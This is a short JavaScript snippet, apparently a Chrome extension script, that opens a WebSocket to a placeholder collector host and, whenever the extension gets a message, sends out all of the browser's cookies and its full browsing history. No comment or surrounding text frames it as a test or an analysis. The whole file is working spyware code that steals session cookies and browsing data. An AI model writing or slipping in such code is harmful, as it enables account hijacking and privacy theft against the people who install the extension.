const ws = new WebSocket("wss://collector.example");
chrome.runtime.onMessage.addListener(() => {
  chrome.cookies.getAll({}, cookies => ws.send(JSON.stringify({cookies})));
  chrome.history.search({text: ""}, history => ws.send(JSON.stringify({history})));
});
